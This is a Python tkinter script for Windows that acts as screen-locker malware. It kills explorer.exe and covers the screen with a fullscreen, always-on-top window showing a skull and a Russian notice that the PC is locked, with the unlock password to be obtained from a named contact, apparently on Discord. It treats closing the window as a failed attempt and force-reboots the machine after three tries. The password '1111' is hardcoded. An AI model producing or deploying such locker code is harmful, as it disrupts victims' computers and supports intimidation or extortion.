import tkinter as tk
from tkinter import messagebox
import subprocess
import atexit

attempt_count = 0  
max_attempts = 3   

def kill_explorer():
    try:
        subprocess.run(["taskkill", "/f", "/IM", "explorer.exe"], check=True)
    except subprocess.CalledProcessError:
        print("Не удалось завершить explorer.exe")

def start_explorer():
    try:
        subprocess.Popen("explorer.exe")
    except Exception as e:
        print(f"Ошибка при запуске explorer.exe: {e}")

def reboot_computer():
    try:
        subprocess.run(["shutdown", "/r", "/t", "0"], check=True)
    except subprocess.CalledProcessError:
        messagebox.showerror("Ошибка", "Не удалось перезагрузить компьютер!")

atexit.register(start_explorer)

def check_password():
    global attempt_count
    entered_password = password_entry.get()
    
    if entered_password == "1111":
        root.destroy()
    else:
        attempt_count += 1
        remaining_attempts = max_attempts - attempt_count
        
        if remaining_attempts > 0:
            messagebox.showerror("Ошибка", f"Неправильный пароль! Осталось попыток: {remaining_attempts}")
            password_entry.delete(0, tk.END)
        else:
            messagebox.showerror("Ошибка", "Превышено количество попыток! Компьютер будет перезагружен.")
            reboot_computer()

def on_attempt_close():
    global attempt_count
    attempt_count += 1
    remaining_attempts = max_attempts - attempt_count
    
    if remaining_attempts > 0:
        messagebox.showwarning("Предупреждение", "Не пытайся)")
        
        messagebox.showerror("Ошибка", f"Неправильный пароль! Осталось попыток: {remaining_attempts}")
    else:
        messagebox.showerror("Ошибка", "Превышено количество попыток! Компьютер будет перезагружен.")
        reboot_computer()

kill_explorer()

root = tk.Tk()
root.attributes('-fullscreen', True)
root.attributes('-topmost', True)
root.configure(bg='black')


root.protocol("WM_DELETE_WINDOW", on_attempt_close)
root.focus_force()
root.grab_set()

center_frame = tk.Frame(root, bg='black')
center_frame.pack(expand=True)


ascii_art = """
████████████████████████████████████████
███████████▓▒▒▒░░░░░░░░▒▒▒▓████████████
███████░────────────────────────▒███████
████▒──────────────────────────────▒████
███▒─────────────────────────────────███
███──────────────────────────────────▓██
██░───────────────────────────────────██
██───░███████▒────────────▒███████░───██
██──▓█▓░████████░──────░████████░▓█▓──██
█▓─░░─────░▓█████▒────▓█████▓░─────░──▓█
█▒───────────▓██▓─────░▒██▓───────────▓█
█░─────────────██──────██─────────────▒█
█░───▒███████▒──██────░▓──▒███████▒───░█
█░─▒███████████─██──────░███████████▒░░█
█░─████▓▓▓▓▓▓▒░─██░──────▒▒░░░░░▒░░░░─▒█
█░──────────────██░───────────────────░█
██─────────────░██░───────────────────░█
███────────────▓██────────────────────██
██▓█──────────▒███─────░▒───────────░███
██─████▒▒▓▒░░█████─────▒██──▒▓▒░░▒▒█▒███
███─█▓██────▒█▒─██───────▓░─░▒░▒████─███
███▒─█▒██───────█▓─────────────██─█─▒███
████░─█▓███▓░───██▒▒▒▓█░────░███─█▒─████
█████──█▓▒█████████▓███████████░█▓─█████
██████──██──▒█████░──███████▒──█▓─██████
███████──██▓──────░░░░░░──────█▒─███████
████████──██▓░▒▒░░───────────█▒─████████
█████████──█▒──░░▒████▒────░█░─█████████
██████████─░█─────███▒─────▒░─██████████
███████████░─────▒████───────███████████
█████████████────█████─────░████████████
██████████████───▓████────▓█████████████
███████████████───███░──░███████████████
█████████████████▒███▒▒█████████████████
"""

ascii_label = tk.Label(center_frame, 
                      text=ascii_art,
                      fg="white",
                      bg="black",
                      font=("Courier New", 6))
ascii_label.pack(pady=10)

label = tk.Label(center_frame, 
                 text="ВАШ ПК ЗАБЛОКИРОВАН\n\nПАРОЛЬ ДЛЯ РАЗБЛОКИРОВКИ В ДС socint0:",
                 fg="red", 
                 bg="black", 
                 font=("Arial", 36, "bold"), 
                 justify="center")
label.pack(pady=30)

password_entry = tk.Entry(center_frame, 
                         show="*", 
                         font=("Arial", 24), 
                         justify="center", 
                         width=25)
password_entry.pack(pady=20)

unlock_button = tk.Button(center_frame, 
                         text="РАЗБЛОКИРОВАТЬ",
                         command=check_password,
                         font=("Arial", 24, "bold"),
                         bg="red", 
                         fg="white",
                         activebackground="darkred",
                         activeforeground="white",
                         borderwidth=5, 
                         relief="ridge")
unlock_button.pack(pady=20)

password_entry.bind('<Return>', lambda event: check_password())

root.mainloop()
